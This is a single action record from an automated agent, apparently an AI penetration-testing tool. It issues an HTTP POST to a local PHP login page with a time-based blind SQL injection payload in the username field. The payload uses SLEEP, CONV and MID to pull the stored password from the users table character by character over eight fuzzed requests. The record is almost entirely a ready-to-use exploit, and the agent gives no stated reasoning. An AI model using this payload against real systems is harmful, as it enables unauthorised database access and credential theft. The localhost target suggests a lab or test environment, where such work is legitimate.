# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"x12345678","submit":"submit","username":"admin' AND SLEEP(CONV(MID((SELECT password FROM users LIMIT 1),{{params(i)}},1),16,10)/10) -- -"},"fuzztag":true,"max-body-size":0,"max-requests":10,"method":"POST","timeout":10,"url":"http://127.0.0.1:32938/index.php","variables":{"i":[1,2,3,4,5,6,7,8]}},"identifier":"time_extract_1_8"}
```

